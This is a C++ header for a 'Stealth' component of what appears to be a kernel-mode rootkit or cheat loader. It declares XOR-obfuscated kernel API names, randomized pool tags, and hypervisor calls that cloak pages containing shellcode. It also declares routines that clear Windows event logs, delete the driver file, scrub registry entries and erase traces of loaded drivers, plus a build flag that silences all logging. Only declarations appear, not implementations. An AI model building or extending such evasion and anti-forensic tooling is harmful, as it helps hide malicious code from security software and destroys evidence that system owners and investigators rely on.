#pragma once

#include <cstdint>
#include <string>
#include <vector>
#include <random>
#include <chrono>
#include <mutex>

class Stealth {
public:

    static void XorCrypt(uint8_t* data, size_t size, uint8_t key);
    static void XorCryptMultiKey(uint8_t* data, size_t size, const uint8_t* key, size_t keyLen);
    static uint8_t GenerateRandomKey();

    struct DeobfuscatedString {
        char buf[64];
        size_t len;
        DeobfuscatedString() : len(0) { memset(buf, 0, sizeof(buf)); }
        ~DeobfuscatedString() { SecureZero(buf, sizeof(buf)); }
        const char* c_str() const { return buf; }
        static void SecureZero(void* p, size_t n) {
            volatile uint8_t* vp = (volatile uint8_t*)p;
            while (n--) *vp++ = 0;
        }
    };

    static DeobfuscatedString Deobfuscate(const uint8_t* encoded, size_t len, uint8_t key);

    enum class KernelAPI {
        NtAddAtom,
        ExAllocatePoolWithTag,
        ExFreePool,
        MmGetPhysicalAddress,
        MmCopyVirtualMemory,
        PsLookupProcessByProcessId,
        ObDereferenceObject,
        PsGetProcessPeb,
        IoGetCurrentProcess,
        RtlCopyMemory,
        MmAllocateIndependentPages,
        MmFreeIndependentPages,
        MmSetPageProtection,
        PsInitialSystemProcess,
        NtQuerySystemInformation,
        RtlAdjustPrivilege,
        COUNT
    };

    static DeobfuscatedString GetKernelAPIName(KernelAPI api);

    static uint32_t GetRandomPoolTag();

    enum class HyperCallID : uint64_t {
        CloakPage       = 0,
        UncloakPage     = 1,
        SwapToExecute   = 2,
        SwapToRead      = 3,
        QueryStatus     = 4,
    };

    struct CloakedPage {
        uint64_t guestVA;
        uint64_t cleanPagePA;
        uint64_t shellcodePagePA;
        size_t   shellcodeSize;
        bool     active;
    };

    static uint64_t AllocateCloakedPage(size_t shellcodeSize);

    static bool WriteCloakedShellcode(uint64_t cloakedVA, const uint8_t* shellcode, size_t size);

    static bool ActivateCloaking(uint64_t cloakedVA);

    static bool DeactivateCloaking(uint64_t cloakedVA);

    static uint64_t IssueVMCALL(HyperCallID callId, uint64_t param1, uint64_t param2);

    static void CleanupAllCloakedPages();

    static void Throttle();
    static void RandomSleep(int minMs, int maxMs);
    static void StartupDelay();

    static uint64_t GetSessionMagic();

    static void ZeroAndFree(uint64_t poolAddr, size_t size);
    static void WipeShellcode(uint64_t addr, size_t size);
    static void ClearEventLogs();
    static void DeleteDriverFile(const wchar_t* path);
    static void ScrubRegistry();
    static void ScrubRegistry(const std::wstring& serviceName);
    static void ResolveLoadedDriverRange(void* deviceHandle, const std::wstring& driverFileName, uint64_t* startOut, uint64_t* endOut);
    static void CleanLoadedDriverTraces(void* deviceHandle, const std::wstring& driverFileName, uint32_t timeDateStamp);
    static void CleanAllTraces();

    static void Initialize();
    static bool IsInitialized();
    static bool IsHypervisorActive();
    static bool DeployHypervisor();

private:
    static bool s_initialized;
    static bool s_hypervisorActive;
    static std::mt19937_64 s_rng;
    static std::mutex s_rngMutex;
    static uint64_t s_sessionMagic;

    static std::chrono::steady_clock::time_point s_lastOpTime;
    static int s_opsThisSecond;
    static std::mutex s_throttleMutex;

    static const uint32_t s_poolTags[];
    static const size_t s_poolTagCount;

    struct ObfuscatedEntry {
        const uint8_t* data;
        size_t len;
        uint8_t key;
    };
    static const ObfuscatedEntry s_obfuscatedAPIs[(int)KernelAPI::COUNT];

    static std::vector<CloakedPage> s_cloakedPages;
    static std::mutex s_cloakMutex;
    static uint64_t s_vmcallMagic;
};

#ifdef STEALTH_BUILD
    #undef LOG_INFO
    #undef LOG_ERROR
    #undef LOG_DEBUG
    #define LOG_INFO(fmt, ...) ((void)0)
    #define LOG_ERROR(fmt, ...) ((void)0)
    #define LOG_DEBUG(fmt, ...) ((void)0)
#endif
